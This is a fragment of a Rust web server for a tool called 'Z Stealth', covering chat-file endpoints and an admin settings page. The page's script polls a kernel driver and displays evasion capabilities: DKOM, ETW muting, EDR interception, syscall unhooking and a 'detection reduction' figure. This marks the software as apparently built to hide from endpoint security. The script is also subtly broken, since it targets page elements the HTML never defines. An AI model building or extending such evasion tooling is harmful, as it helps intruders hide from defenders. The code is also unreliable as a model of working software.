    query: web::Query<HashMap<String, String>>,
    share_state: web::Data<ShareState>,
    req: HttpRequest,
    body: web::Bytes,
) -> Result<HttpResponse, Error> {
    let token = token.into_inner();
    let Some(share) = share_state.get_share(&token).await else {
        return Ok(HttpResponse::NotFound().body("Invalid or expired share link"));
    };
    if let Err(response) = enforce_share_limit(&share, &req).await {
        return Ok(response);
    }
    
    let relative_path = query.get("p").map(String::as_str).unwrap_or("");
    let Some(path) = resolve_shared_path(&share.root_path, relative_path) else {
        return Ok(HttpResponse::NotFound().body("File not found"));
    };
    if !path.is_file() {
        return Ok(HttpResponse::BadRequest().body("Requested path is not a file"));
    }
    if path.extension().and_then(|e| e.to_str()).unwrap_or("").to_lowercase() != "chat" {
        return Ok(HttpResponse::BadRequest().body("Invalid file type: must be .chat"));
    }
    
    tokio::fs::write(&path, body).await?;
    Ok(HttpResponse::Ok().body("Saved successfully"))
}

#[post("/api/chat/save-new")]
pub async fn save_new_chat_api(
    req: HttpRequest,
    body: web::Bytes,
    query: web::Query<HashMap<String, String>>,
) -> impl Responder {
    if !is_authenticated(&req).await {
        return HttpResponse::Unauthorized().body("Unauthorized");
    }
    
    let name = query.get("name").map(|n| n.as_str()).unwrap_or("stealth_chat");
    let sanitized = sanitize_filename::sanitize(name);
    let filename = if sanitized.is_empty() {
        "stealth_chat.chat".to_string()
    } else if sanitized.to_lowercase().ends_with(".chat") {
        sanitized
    } else {
        format!("{}.chat", sanitized)
    };

    let chats_dir = match std::env::current_exe() {
        Ok(mut path) => {
            path.pop(); // Remove executable name
            path.push("chats");
            path
        }
        Err(_) => {
            let mut path = std::env::current_dir().unwrap_or_else(|_| PathBuf::from("."));
            path.push("chats");
            path
        }
    };

    if let Err(e) = std::fs::create_dir_all(&chats_dir) {
        return HttpResponse::InternalServerError().body(format!("Failed to create chats directory: {}", e));
    }

    let dest_path = chats_dir.join(filename);

    match tokio::fs::write(&dest_path, body).await {
        Ok(_) => {
            let path_str = dest_path.to_string_lossy().into_owned();
            HttpResponse::Ok()
                .content_type("application/json")
                .body(format!(r#"{{"status":"success","path":"{}"}}"#, path_str.replace('\\', "/")))
        }
        Err(e) => HttpResponse::InternalServerError().body(format!("Failed to write chat container: {}", e)),
    }
}

#[get("/admin/settings")]
pub async fn admin_settings(
    req: HttpRequest,
) -> impl Responder {
    if !is_authenticated(&req).await {
        return HttpResponse::Found()
            .append_header(("Location", "/login"))
            .finish();
    }

    HttpResponse::Ok()
        .content_type("text/html; charset=utf-8")
        .body(render_admin_settings_page())
}

fn render_admin_settings_page() -> String {
    let fs_enabled = crate::file_operations::file_server::FILESYSTEM_ENABLED.load(std::sync::atomic::Ordering::Relaxed);
    let (fs_checked, status_class, status_text) = if fs_enabled {
        ("checked", "enabled", "Enabled")
    } else {
        ("", "disabled", "Disabled")
    };

    format!(r#"<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>Settings — Z Stealth</title>
  <link href="https://fonts.googleapis.com/css2?family=Plus+Jakarta+Sans:wght@400;500;600;700&display=swap" rel="stylesheet">
  <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
  <style>
    :root {{
      --primary-color: #6D28D9;
      --primary-dark: #5B21B6;
      --primary-light: #7C3AED;
      --secondary-color: #7C3AED;
      --background-color: #0A0B1A;
      --card-background: #1A1B2B;
      --text-primary: #FFFFFF;
      --text-secondary: #94A3B8;
      --border-color: #2D2E3D;
      --hover-color: #5B21B6;
      --success-color: #22c55e;
      --error-color: #EF4444;
      --warning-color: #f59e0b;
      --glass-bg: rgba(26, 27, 43, 0.7);
      --glass-border: rgba(255, 255, 255, 0.08);
      --shadow-sm: 0 1px 2px 0 rgba(0, 0, 0, 0.35);
      --shadow-md: 0 6px 12px -2px rgba(0, 0, 0, 0.45);
      --shadow-lg: 0 22px 35px -8px rgba(0, 0, 0, 0.55);
      --shadow-xl: 0 30px 50px -12px rgba(0, 0, 0, 0.65);
    }}
    * {{margin:0;padding:0;box-sizing:border-box}}
    body {{font-family:'Plus Jakarta Sans',system-ui,sans-serif;background:var(--background-color);color:var(--text-primary);min-height:100vh}}
    
    .navbar {{
        display: flex;
        justify-content: space-between;
        align-items: center;
        padding: 1.25rem 2rem;
        background: var(--glass-bg);
        border-bottom: 1px solid var(--glass-border);
        box-shadow: var(--shadow-lg);
        position: sticky;
        top: 0;
        z-index: 100;
        backdrop-filter: blur(10px);
        -webkit-backdrop-filter: blur(10px);
        transition: all 0.3s ease;
    }}
    .navbar:hover {{
        box-shadow: var(--shadow-xl);
        background: var(--card-background);
    }}
    .nav-controls {{
        display: flex;
        align-items: center;
        gap: 0.5rem;
        background: rgba(0, 0, 0, 0.25);
        padding: 0.25rem 0.5rem;
        border-radius: 0.75rem;
        border: 1px solid var(--border-color);
    }}
    .nav-btn {{
        background: transparent;
        border: none;
        color: var(--text-secondary);
        font-size: 0.95rem;
        cursor: pointer;
        padding: 0.4rem 0.6rem;
        border-radius: 0.5rem;
        display: flex;
        align-items: center;
        justify-content: center;
        transition: all 0.2s ease;
        text-decoration: none;
    }}
    .nav-btn:hover {{
        color: var(--text-primary);
        background: rgba(255, 255, 255, 0.08);
    }}
    .navbar-brand {{
        display: flex;
        align-items: center;
        gap: 1.25rem;
        text-decoration: none;
        color: var(--text-primary);
        transition: all 0.3s ease;
    }}
    .navbar-brand:hover {{
        transform: translateX(3px);
    }}
    .navbar-logo {{
        height: 40px;
        width: 40px;
        border-radius: 12px;
        background: var(--background-color);
        padding: 8px;
        box-shadow: var(--shadow-md);
        transition: all 0.3s ease;
        color: var(--primary-color);
    }}
    .navbar-brand:hover .navbar-logo {{
        transform: rotate(5deg) scale(1.1);
        box-shadow: var(--shadow-lg);
    }}
    .navbar-title {{
        font-size: 1.5rem;
        font-weight: 700;
        background: linear-gradient(135deg, var(--text-primary) 30%, var(--primary-light));
        -webkit-background-clip: text;
        -webkit-text-fill-color: transparent;
        letter-spacing: -0.5px;
    }}
    .navbar-links {{
        display: flex;
        align-items: center;
        gap: 0.75rem;
    }}
    .navbar-link {{
        color: var(--text-secondary);
        text-decoration: none;
        font-size: 0.925rem;
        font-weight: 600;
        padding: 0.5rem 0.9rem;
        border-radius: 0.75rem;
        transition: all 0.25s cubic-bezier(0.4, 0, 0.2, 1);
        border: 1px solid transparent;
        position: relative;
        display: flex;
        align-items: center;
        gap: 0.5rem;
    }}
    .navbar-link i {{
        font-size: 0.85rem;
        opacity: 0.85;
    }}
    .navbar-link:hover {{
        color: var(--text-primary);
        background: rgba(255, 255, 255, 0.05);
        border-color: rgba(255, 255, 255, 0.05);
    }}
    .navbar-link.active {{
        color: var(--text-primary);
        background: rgba(109, 40, 217, 0.15);
        border-color: rgba(109, 40, 217, 0.3);
    }}
    .navbar-link.active::after {{
        content: "";
        position: absolute;
        bottom: -1.25rem;
        left: 10%;
        width: 80%;
        height: 2px;
        background: linear-gradient(90deg, transparent, var(--primary-light), transparent);
    }}
    .btn-logout {{
        background: transparent;
        border: none;
        cursor: pointer;
    }}
    .btn-logout:hover {{
        color: var(--error-color) !important;
        background: rgba(239, 68, 68, 0.08) !important;
        border-color: rgba(239, 68, 68, 0.2) !important;
    }}
    
    .page {{
        max-width: 900px;
        margin: 2.5rem auto;
        padding: 0 2rem;
    }}
    .page-header {{
        margin-bottom: 2rem;
    }}
    .page-title {{
        font-size: 2rem;
        font-weight: 700;
        margin-bottom: 0.5rem;
        letter-spacing: -0.5px;
    }}
    .page-sub {{
        color: var(--text-secondary);
        font-size: 1.05rem;
    }}
    
    .control-card {{
        display: flex;
        justify-content: space-between;
        align-items: center;
        background: var(--card-background);
        border: 1px solid var(--border-color);
        padding: 1.5rem 2rem;
        border-radius: 1rem;
        box-shadow: var(--shadow-md);
        margin-bottom: 1.5rem;
    }}
    .control-info h3 {{
        font-size: 1.2rem;
        margin-bottom: 0.375rem;
        display: flex;
        align-items: center;
        gap: 0.5rem;
    }}
    .control-info p {{
        color: var(--text-secondary);
        font-size: 0.95rem;
    }}
    .control-toggle {{
        display: flex;
        align-items: center;
        gap: 1rem;
    }}
    .switch {{
        position: relative;
        display: inline-block;
        width: 50px;
        height: 26px;
    }}
    .switch input {{
        opacity: 0;
        width: 0;
        height: 0;
    }}
    .slider {{
        position: absolute;
        cursor: pointer;
        top: 0;
        left: 0;
        right: 0;
        bottom: 0;
        background-color: #374151;
        transition: .4s;
    }}
    .slider:before {{
        position: absolute;
        content: "";
        height: 18px;
        width: 18px;
        left: 4px;
        bottom: 4px;
        background-color: white;
        transition: .4s;
    }}
    input:checked + .slider {{
        background-color: var(--primary-color);
    }}
    input:focus + .slider {{
        box-shadow: 0 0 1px var(--primary-color);
    }}
    input:checked + .slider:before {{
        transform: translateX(24px);
    }}
    .slider.round {{
        border-radius: 34px;
    }}
    .slider.round:before {{
        border-radius: 50%;
    }}
    .status-text {{
        font-weight: 600;
        font-size: 0.95rem;
    }}
    .status-text.enabled {{
        color: var(--success-color);
    }}
    .status-text.disabled {{
        color: var(--error-color);
    }}
    
    .toast {{
        position: fixed;
        bottom: 2rem;
        right: 2rem;
        background: var(--card-background);
        border: 1px solid var(--border-color);
        border-left: 4px solid var(--success-color);
        color: var(--text-primary);
        padding: 1rem 1.5rem;
        border-radius: 0.75rem;
        box-shadow: var(--shadow-xl);
        z-index: 1000;
        font-weight: 500;
        animation: slideIn 0.3s cubic-bezier(0.4, 0, 0.2, 1);
        transition: all 0.3s ease;
    }}
    .toast.hide {{
        opacity: 0;
        transform: translateY(20px);
    }}
    @keyframes slideIn {{
        from {{ transform: translateY(20px); opacity: 0; }}
        to {{ transform: translateY(0); opacity: 1; }}
    }}
  </style>
</head>
<body>
<nav class="navbar">
  <a href="/?p=/" class="navbar-brand">
    <svg class="navbar-logo" viewBox="0 0 24 24">
      <path fill="currentColor" d="M12,11.5A2.5,2.5 0 0,1 9.5,9A2.5,2.5 0 0,1 12,6.5A2.5,2.5 0 0,1 14.5,9A2.5,2.5 0 0,1 12,11.5M12,2A10,10 0 0,0 2,12A10,10 0 0,0 12,22A10,10 0 0,0 22,12A10,10 0 0,0 12,2M12,4A8,8 0 0,1 20,12A8,8 0 0,1 12,20A8,8 0 0,1 4,12A8,8 0 0,1 12,4Z"/>
    </svg>
    <span class="navbar-title">Z Stealth</span>
  </a>
  <div class="nav-controls">
    <button id="navBack" class="nav-btn" title="Go Back">
      <svg viewBox="0 0 24 24" style="width:18px;height:18px;"><path fill="currentColor" d="M15.41,16.58L10.83,12L15.41,7.41L14,6L8,12L14,18L15.41,16.58Z"/></svg>
    </button>
    <button id="navForward" class="nav-btn" title="Go Forward">
      <svg viewBox="0 0 24 24" style="width:18px;height:18px;"><path fill="currentColor" d="M8.59,16.58L13.17,12L8.59,7.41L10,6L16,12L10,18L8.59,16.58Z"/></svg>
    </button>
    <a href="/?p=/" class="nav-btn" title="Home Folder">
      <svg viewBox="0 0 24 24" style="width:18px;height:18px;"><path fill="currentColor" d="M10,20V14H14V20H19V12H22L12,3L2,12H5V20H10Z"/></svg>
    </a>
  </div>
  <div class="navbar-links">
    <a href="/call/new" class="navbar-link" target="_blank" title="Start a secure audio/video call"><i class="fas fa-phone"></i> New Call</a>
    <a href="/chat/viewer" class="navbar-link" title="Secure Encrypted Chat"><i class="fas fa-comment-dots"></i> Secure Chat</a>
    <a href="/?p=/" class="navbar-link">Files</a>
    <a href="/admin/shares" class="navbar-link">Shares</a>
    <a href="/admin/settings" class="navbar-link active">Settings</a>
    <button onclick="logout()" class="navbar-link btn-logout">Logout</button>
  </div>
</nav>
<div class="page">
  <div class="page-header">
    <h1 class="page-title">⚙️ Settings</h1>
    <p class="page-sub">Manage global system settings and administrative permissions.</p>
  </div>
  <div class="control-card">
    <div class="control-info">
      <h3>📁 Global File System Access</h3>
      <p>Enable or disable all admin file explorer views and file operation APIs.</p>
    </div>
    <div class="control-toggle">
      <label class="switch">
        <input type="checkbox" id="fsToggle" {fs_checked} onchange="toggleFS()">
        <span class="slider round"></span>
      </label>
      <span id="fsStatusText" class="status-text {status_class}">{status_text}</span>
    </div>
  </div>
</div>
<script>
  function showToast(msg, err) {{
    const t = document.createElement('div');
    t.className = 'toast';
    t.textContent = msg;
    if (err) t.style.borderLeftColor = '#ef4444';
    document.body.appendChild(t);
    setTimeout(() => {{ t.classList.add('hide'); setTimeout(() => t.remove(), 300); }}, 2500);
  }}

  window.logout = function() {{
    document.cookie = "ztl_session=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/;";
    window.location.href = "/login";
  }};

  document.addEventListener('DOMContentLoaded', function() {{
    var navBack = document.getElementById('navBack');
    var navForward = document.getElementById('navForward');
    if (navBack) {{
      navBack.addEventListener('click', function() {{
        window.history.back();
      }});
    }}
    if (navForward) {{
      navForward.addEventListener('click', function() {{
        window.history.forward();
      }});
    }}
  }});

  async function toggleFS() {{
    const toggle = document.getElementById('fsToggle');
    const statusText = document.getElementById('fsStatusText');
    try {{
      const response = await fetch('/api/admin/toggle-fs', {{
        method: 'POST',
        headers: {{ 'Content-Type': 'application/json' }}
      }});
      const result = await response.json();
      if (result.success) {{
        toggle.checked = result.enabled;
        if (result.enabled) {{
          statusText.textContent = 'Enabled';
          statusText.className = 'status-text enabled';
        }} else {{
          statusText.textContent = 'Disabled';
          statusText.className = 'status-text disabled';
        }}
        showToast('File system ' + (result.enabled ? 'enabled' : 'disabled') + ' ✓');
      }} else {{
        showToast('Action failed', true);
        toggle.checked = !toggle.checked;
      }}
    }} catch (e) {{
      console.error(e);
      showToast('Network error', true);
      toggle.checked = !toggle.checked;
    }}
  }}

  /* ── Kernel Status polling ─────────────────────────────────────────────── */
  const CAP_LABELS = {{
    dkom:           {{ label: 'DKOM',          icon: '👁️' }},
    etw_patch:      {{ label: 'ETW/ESF Mute',  icon: '🔇' }},
    edr_intercept:  {{ label: 'EDR Intercept', icon: '🚫' }},
    syscall_unhook: {{ label: 'Unhook',         icon: '🪝' }},
    ebpf:           {{ label: 'eBPF',           icon: '🐝' }},
    esf_mute:       {{ label: 'ESF Mute',       icon: '🍎' }},
  }};

  async function refreshKernel() {{
    try {{
      const r = await fetch('/api/admin/kernel-status', {{ cache: 'no-cache' }});
      if (!r.ok) {{ setKernelError('HTTP ' + r.status); return; }}
      const d = await r.json();

      // Dot + badge
      const dot   = document.getElementById('kernelDot');
      const badge = document.getElementById('kernelBadge');
      if (d.driver_loaded) {{
        dot.style.background   = '#22c55e';
        badge.style.background = 'rgba(34,197,94,.15)';
        badge.style.color      = '#22c55e';
        badge.textContent      = 'LOADED';
      }} else {{
        dot.style.background   = '#ef4444';
        badge.style.background = 'rgba(239,68,68,.15)';
        badge.style.color      = '#ef4444';
        badge.textContent      = 'NOT LOADED';
      }}

      // Meta line
      document.getElementById('kernelMeta').textContent =
        document.getElementById('kernelMeta').textContent =
          d.platform + ' ' + String.fromCharCode(183) + ' ' + d.arch + ' ' + String.fromCharCode(183) + ' IPC: ' + d.ipc_channel;

      // Capability pills
      const capsEl = document.getElementById('kernelCaps');
      capsEl.innerHTML = '';
      const caps = d.capabilities || {{}};
      for (const [key, info] of Object.entries(CAP_LABELS)) {{
        const active = !!caps[key];
        const pill = document.createElement('span');
        var bg  = active ? 'rgba(34,197,94,.12)' : 'rgba(239,68,68,.1)';
        var col = active ? '#4ade80' : '#f87171';
        var brd = active ? 'rgba(34,197,94,.3)'  : 'rgba(239,68,68,.25)';
        pill.style.cssText = 'display:inline-flex;align-items:center;gap:.25rem;padding:.2rem .55rem;border-radius:9999px;font-size:.72rem;font-weight:600;background:' + bg + ';color:' + col + ';border:1px solid ' + brd + ';';
        var chk = active ? '\u2713' : '\u2717';
        pill.textContent = info.icon + ' ' + info.label + ' ' + chk;
        capsEl.appendChild(pill);
      }}

      // Detection reduction
      var pct = d.detection_reduction_pct || 0;
      var redEl = document.getElementById('kernelReduction');
      if (pct > 0) {{
        redEl.innerHTML = 'Detection reduction: <span style="color:#4ade80;font-weight:700">-' + pct + '%</span>';
      }} else {{
        redEl.innerHTML = '<span style="color:#6b7280">No driver - operating in userland-only mode</span>';
      }}

      // Timestamp
      document.getElementById('kernelTs').textContent =
        'Updated ' + new Date().toLocaleTimeString();

    }} catch (e) {{
      setKernelError(e.message);
    }}
  }}

  function setKernelError(msg) {{
    const dot = document.getElementById('kernelDot');
    dot.style.background = '#6b7280';
    document.getElementById('kernelBadge').textContent = 'ERROR';
    document.getElementById('kernelMeta').textContent = msg;
  }}

  // Initial load + 30s auto-refresh
  refreshKernel();
  setInterval(refreshKernel, 30000);
</script>
</body>
</html>"#,
        fs_checked = fs_checked,
        status_class = status_class,
        status_text = status_text,
    )
}
